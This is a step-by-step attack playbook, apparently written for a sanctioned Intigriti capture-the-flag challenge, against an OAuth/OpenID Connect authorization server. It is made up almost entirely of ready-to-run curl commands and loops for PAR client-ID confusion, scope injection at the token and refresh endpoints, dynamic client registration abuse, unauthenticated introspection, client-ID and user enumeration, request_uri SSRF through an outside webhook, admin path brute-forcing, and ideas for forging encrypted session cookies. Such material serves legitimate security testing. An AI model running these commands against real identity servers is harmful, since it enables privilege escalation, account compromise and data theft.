# Pass 37 — Direct Attack on login.pwn.intigriti.rocks (Authorization Server)

**Strategy shift**: 35 passes proved the researcher-role surface is fully locked. We're now attacking the auth server directly to escalate our role/scopes. Everything below is research-backed, not guesswork.

Same rules: rate >=2.5s, `X-Intigriti-Username: treyky`, flag string -> local scratch only.

---

## PHASE 1: RECONNAISSANCE (Do this first, everything else depends on it)

### 1A. Pull the Discovery Document

```bash
curl -s -H "X-Intigriti-Username: treyky" \
  "https://login.pwn.intigriti.rocks/.well-known/openid-configuration" | jq .
```

**Record ALL of these fields:**
- `issuer`
- `authorization_endpoint`
- `token_endpoint`
- `userinfo_endpoint`
- `introspection_endpoint`
- `revocation_endpoint`
- `device_authorization_endpoint`
- `pushed_authorization_request_endpoint` (PAR — this is our #1 attack vector)
- `backchannel_authentication_endpoint` (CIBA)
- `end_session_endpoint`
- `check_session_iframe`
- `jwks_uri`
- `registration_endpoint` ← **If this exists, game over — skip to Phase 2C**
- `scopes_supported` ← **Critical: tells us what scopes EXIST**
- `grant_types_supported`
- `response_types_supported`
- `token_endpoint_auth_methods_supported`
- `request_uri_parameter_supported` ← **If true, SSRF via request_uri is live**
- `require_pushed_authorization_requests`
- `code_challenge_methods_supported`

Also try the OAuth metadata endpoint:
```bash
curl -s -H "X-Intigriti-Username: treyky" \
  "https://login.pwn.intigriti.rocks/.well-known/oauth-authorization-server" | jq .
```

### 1B. Pull the JWKS (signing keys)

```bash
curl -s -H "X-Intigriti-Username: treyky" \
  "https://login.pwn.intigriti.rocks/.well-known/openid-configuration/jwks" | jq .
```

Record key type (RSA/EC), key IDs, and algorithms. We'll need these for token forgery.

### 1C. Extract the Client ID

The SPA's client_id is in the bootstrap HTML of app.pwn. We already found `env_state` in pass 29. If you don't have the client_id cached:

```bash
curl -s -H "X-Intigriti-Username: treyky" \
  "https://app.pwn.intigriti.rocks/" | grep -oP 'client_id["\s:=]+\K[^"&\s,}]+'
```

Also look for ANY other client_id references:
```bash
curl -s "https://app.pwn.intigriti.rocks/" | grep -iP '(client.?id|clientId|client_id)'
```

Record the client_id. Call it `SPA_CLIENT_ID` below.

---

## PHASE 2: HIGH-PROBABILITY ATTACKS (in priority order)

### 2A. PAR Client-ID Confusion (CVE: GHSA-mxv6, CVSS 8.2)

**What**: The PAR endpoint (`/connect/par`) in unpatched Duende IdentityServer does NOT bind the authenticated client to the client_id in the pushed request. You can authenticate as Client A but push a request for Client B.

**Why it matters**: If there's an admin/triage/internal client_id with broader scopes, we can push an authorization request targeting THAT client using our own credentials, then complete the flow and get a token with their scopes.

**Requires**: PAR endpoint enabled (it's ON by default in Duende). Server must be running a version before the patch (pre-7.0.10/7.1.3/7.2.5/7.3.5/7.4.13/8.0.9).

```bash
# First, test if PAR endpoint exists
PAR_ENDPOINT="https://login.pwn.intigriti.rocks/connect/par"

curl -s -X POST "$PAR_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "client_id=${SPA_CLIENT_ID}&response_type=code&scope=openid&redirect_uri=https://app.pwn.intigriti.rocks/callback"
```

If PAR responds (200/201 with request_uri), it's live. Now test the confusion:

```bash
# Try pushing as OUR client but requesting scopes we shouldn't have
# Use whatever elevated scopes the discovery doc shows
curl -s -X POST "$PAR_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "client_id=${SPA_CLIENT_ID}&response_type=code&scope=openid+core_platform:read+core_platform:write+ai_agents.read+support_api&redirect_uri=https://app.pwn.intigriti.rocks/callback&code_challenge=$(echo -n test12345678901234567890123456789012345678901234567 | sha256sum | cut -d' ' -f1 | xxd -r -p | base64url)&code_challenge_method=S256"
```

If that returns a `request_uri`, use it in the authorize flow:
```bash
# Navigate to this URL in the browser (or curl with cookie):
# https://login.pwn.intigriti.rocks/connect/authorize?client_id=${SPA_CLIENT_ID}&request_uri=${RETURNED_REQUEST_URI}
```

**KEY TEST — Client ID mismatch:**
If there are other client_ids (found via enumeration in 2E), try:
```bash
curl -s -X POST "$PAR_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "client_id=TRIAGE_CLIENT_ID&response_type=code&scope=openid+core_platform:read+core_platform:write&redirect_uri=https://app.pwn.intigriti.rocks/callback"
```

A success here means we can forge authorization requests for privileged clients.

### 2B. Scope Injection at Token Endpoint

**What**: The OAuth RFC does NOT define a `scope` parameter for the authorization_code token exchange. But some servers accept it and issue tokens with the requested (elevated) scope without checking it against the original authorization.

**Source**: Confirmed by PortSwigger and Doyensec — real-world vuln.

```bash
TOKEN_ENDPOINT="https://login.pwn.intigriti.rocks/connect/token"

# Step 1: Do a normal authorize flow to get an authorization code
# (use browser with your session, capture the code from the redirect)

# Step 2: Exchange the code but ADD elevated scopes
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=${AUTH_CODE}&redirect_uri=https://app.pwn.intigriti.rocks/callback&client_id=${SPA_CLIENT_ID}&scope=openid+core_platform:read+core_platform:write+ai_agents.read+support_api+communication_api+attack_surface:read"
```

Also try with the code_verifier if PKCE is required:
```bash
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=${AUTH_CODE}&redirect_uri=https://app.pwn.intigriti.rocks/callback&client_id=${SPA_CLIENT_ID}&code_verifier=${PKCE_VERIFIER}&scope=openid+core_platform:read+core_platform:write"
```

**Check the response**: If the returned `scope` field includes scopes you didn't originally authorize, we've escalated.

### 2C. Dynamic Client Registration

**Duende uses `/connect/dcr` (NOT `/connect/register`).** Also try the standard path.

```bash
# Try the Duende-specific DCR endpoint
curl -s -X POST "https://login.pwn.intigriti.rocks/connect/dcr" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/json" \
  -d '{
    "redirect_uris": ["https://app.pwn.intigriti.rocks/callback"],
    "grant_types": ["authorization_code", "client_credentials"],
    "response_types": ["code"],
    "token_endpoint_auth_method": "none",
    "scope": "openid core_platform:read core_platform:write ai_agents.read support_api",
    "client_name": "test-researcher-client"
  }'

# Try the standard OIDC DCR endpoint
curl -s -X POST "https://login.pwn.intigriti.rocks/connect/register" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/json" \
  -d '{
    "redirect_uris": ["https://app.pwn.intigriti.rocks/callback"],
    "grant_types": ["authorization_code", "client_credentials"],
    "response_types": ["code"],
    "token_endpoint_auth_method": "none",
    "scope": "openid core_platform:read core_platform:write"
  }'

# Also try /register, /openid/register, /api/register
for path in /register /openid/register /api/register /api/v1/clients; do
  echo "=== Trying $path ==="
  curl -s -X POST "https://login.pwn.intigriti.rocks${path}" \
    -H "X-Intigriti-Username: treyky" \
    -H "Content-Type: application/json" \
    -d '{"redirect_uris":["https://app.pwn.intigriti.rocks/callback"],"grant_types":["client_credentials"],"scope":"openid core_platform:read core_platform:write"}'
  sleep 3
done
```

**If ANY returns 201 with a `client_id` and `client_secret`**: use them to get a token with `client_credentials` grant:
```bash
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=client_credentials&client_id=${NEW_CLIENT_ID}&client_secret=${NEW_SECRET}&scope=core_platform:read+core_platform:write"
```

### 2D. Introspection Endpoint (Unauthenticated)

**What**: Pre-7.0.11 Duende allowed public clients to call introspection without auth. If the server is unpatched, we can inspect tokens and discover what scopes/claims exist.

```bash
INTROSPECT_ENDPOINT="https://login.pwn.intigriti.rocks/connect/introspect"

# Try with our own access token (extracted from cookie or PAT)
curl -s -X POST "$INTROSPECT_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "token=${OUR_ACCESS_TOKEN}&client_id=${SPA_CLIENT_ID}"

# Try without any client auth
curl -s -X POST "$INTROSPECT_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "token=${OUR_ACCESS_TOKEN}"
```

If introspection works without auth, the response reveals the token's claims, scopes, and audience — intel for all other attacks.

### 2E. Client ID Enumeration via Error Differentials

Different endpoints leak whether a client_id exists based on error messages.

```bash
AUTH_ENDPOINT="https://login.pwn.intigriti.rocks/connect/authorize"

# Test valid client_id (SPA) vs invalid ones
# Record the EXACT error message/page for each
for client in \
  "${SPA_CLIENT_ID}" \
  "admin" "triage" "internal" "api" "dashboard" "backoffice" \
  "management" "platform" "worker" "service" "bot" "system" \
  "intigriti" "intigriti-admin" "intigriti-triage" "intigriti-api" \
  "intigriti-web" "intigriti-internal" "researcher" "company" \
  "pwn" "pwn-admin" "pwn-api" "pwn-triage" "pwn-internal" \
  "flagproject" "ctf" "challenge" \
  "ai-agent" "ai-triage" "summarizer" "classifier" \
  "spa" "web" "app" "frontend" "backend" \
  "${SPA_CLIENT_ID}-admin" "${SPA_CLIENT_ID}-api" \
  "IdentityServerAdmin" "is-admin" "identity-admin" \
  "configuration" "config-api" \
  ; do
  echo "=== client_id: $client ==="
  RESP=$(curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    "${AUTH_ENDPOINT}?client_id=${client}&response_type=code&scope=openid&redirect_uri=https://example.com/cb")
  echo "$RESP"
  sleep 2.5
done
```

**What to look for**: Different HTTP status codes or response sizes between valid and invalid client_ids. A 302 redirect = valid client. A specific error page = invalid. Any client that gets a DIFFERENT response than the obviously-invalid ones is a real client.

Also try at the PAR endpoint — error messages may differ:
```bash
for client in admin triage internal api dashboard; do
  echo "=== PAR client_id: $client ==="
  curl -s -X POST "$PAR_ENDPOINT" \
    -H "X-Intigriti-Username: treyky" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "client_id=${client}&response_type=code&scope=openid&redirect_uri=https://example.com/cb" \
    | head -c 500
  echo
  sleep 2.5
done
```

### 2F. Alternative Grant Types

```bash
# Client Credentials — if SPA client allows it (usually not, but CTF...)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=client_credentials&client_id=${SPA_CLIENT_ID}&scope=openid+core_platform:read+core_platform:write"

# Resource Owner Password Credentials (if supported)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=password&client_id=${SPA_CLIENT_ID}&username=treyky&password=anything&scope=openid+core_platform:read+core_platform:write"

# Device Authorization (if endpoint exists)
DEVICE_ENDPOINT="https://login.pwn.intigriti.rocks/connect/deviceauthorization"
curl -s -X POST "$DEVICE_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "client_id=${SPA_CLIENT_ID}&scope=openid+core_platform:read+core_platform:write"

# CIBA (Client-Initiated Backchannel Authentication)
CIBA_ENDPOINT="https://login.pwn.intigriti.rocks/connect/ciba"
curl -s -X POST "$CIBA_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "client_id=${SPA_CLIENT_ID}&scope=openid+core_platform:read&login_hint=treyky"
```

---

## PHASE 3: MEDIUM-PROBABILITY ATTACKS

### 3A. WebFinger User Enumeration

```bash
# Enumerate users/admin accounts
for user in admin triage system bot service intigriti flagproject ctf; do
  echo "=== webfinger: $user ==="
  curl -s -H "X-Intigriti-Username: treyky" \
    "https://login.pwn.intigriti.rocks/.well-known/webfinger?resource=acct:${user}@login.pwn.intigriti.rocks&rel=http://openid.net/specs/connect/1.0/issuer"
  sleep 2.5
done
```

200 = user exists. 404 = doesn't. Any 200 gives us admin/service account names.

### 3B. request_uri SSRF

If the discovery doc shows `request_uri_parameter_supported: true`:

```bash
# Test if the server fetches arbitrary URLs via request_uri
curl -s -H "X-Intigriti-Username: treyky" \
  "${AUTH_ENDPOINT}?client_id=${SPA_CLIENT_ID}&response_type=code&request_uri=https://YOUR_BURP_COLLABORATOR_OR_WEBHOOK"
```

If the server makes an outbound request, we can probe internal services.

### 3C. Admin/Management Endpoint Discovery

```bash
for path in \
  /admin /manage /diagnostics /grants /health /status \
  /api/v1/clients /api/v1/scopes /api/v1/users \
  /api/admin /api/configuration \
  /Account/Login /Account/Register \
  /Account/ForgotPassword /Account/ResetPassword \
  /connect/dcr /connect/register \
  /Saml2 /saml2/metadata \
  /_configuration /_framework \
  /swagger /swagger/v1/swagger.json \
  /api-docs /openapi \
  ; do
  echo "=== $path ==="
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    "https://login.pwn.intigriti.rocks${path}"
  sleep 2.5
done
```

Any non-404 response = attack surface. Pay special attention to:
- 200 = page exists and is accessible
- 302 = page exists but redirects (maybe to login — means admin panel exists!)
- 401/403 = page exists but requires auth
- 405 = endpoint exists but wrong method

### 3D. Scope Injection via Refresh Token

If you obtained a refresh_token during normal auth flow:

```bash
# Try escalating scopes during token refresh
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "X-Intigriti-Username: treyky" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=refresh_token&refresh_token=${REFRESH_TOKEN}&client_id=${SPA_CLIENT_ID}&scope=openid+core_platform:read+core_platform:write+support_api"
```

---

## PHASE 4: TOKEN/COOKIE ANALYSIS AND FORGERY

### 4A. Decode Any JWT Tokens

If the access token is a JWT (not opaque):
```bash
# Split and base64-decode the JWT
echo "$ACCESS_TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq .
```

This reveals: claims, scopes, roles, audience, issuer. Even if we can't forge it, it tells us the EXACT field names the backend checks.

### 4B. Examine the Session Cookie Structure

The `__Host-Intigriti.Web.Researcher` cookie is ASP.NET Core Data Protection encrypted (CfDJ8 prefix). It's AES-256-CBC + HMAC-SHA256.

**Key location candidates in EKS/AWS:**
- S3 bucket (the CDK bootstrap bucket? `cdk-hnb659fds-assets-172914327438-eu-west-1`)
- AWS Systems Manager Parameter Store
- Container-local `~/.aspnet/DataProtection-Keys` (ephemeral, shared via volume)
- Redis or database

The CDK bucket is locked, but check if the Data Protection keys are in a DIFFERENT S3 bucket:
```bash
# Check if there are any S3 references in the env_state
curl -s "https://app.pwn.intigriti.rocks/" | grep -iP '(s3|bucket|dataprotection|keyring)'
```

### 4C. Test Token at Different Endpoints

Use the same access token / session cookie against login.pwn directly:
```bash
# UserInfo — reveals our claims
curl -s -H "X-Intigriti-Username: treyky" \
  -H "Authorization: Bearer ${ACCESS_TOKEN}" \
  "https://login.pwn.intigriti.rocks/connect/userinfo" | jq .

# Check session
curl -s -H "X-Intigriti-Username: treyky" \
  -H "Cookie: __Host-Intigriti.Web.Researcher=${COOKIE}" \
  "https://login.pwn.intigriti.rocks/connect/checksession"
```

---

## WHAT SUCCESS LOOKS LIKE

Any of these is a win:
1. **Scope injection works** → token with `core_platform:read/write` → `GET /api/core/researcher/submissions/FLAGPROJECT-MSH5B19R` (or the equivalent triage endpoint) → flag
2. **PAR confusion works** → push request for privileged client → complete flow → elevated token → flag
3. **DCR exists** → register client with admin scopes → `client_credentials` token → flag
4. **Alternative grant type works** → token with elevated scopes → flag
5. **Admin panel found** → authenticate → read submissions → flag
6. **Client ID discovered** → use privileged client's flow → flag

---

## RECORDING

- Write full results to `vm-results/37-auth-server-recon.md`
- If discovery doc reveals unexpected endpoints/scopes, those are the top priority
- If ANY attack produces an elevated token, immediately try:
  ```
  GET /api/core/researcher/submissions/FLAGPROJECT-MSH5B19R
  ```
  with the new token. Flag string → local scratch ONLY.
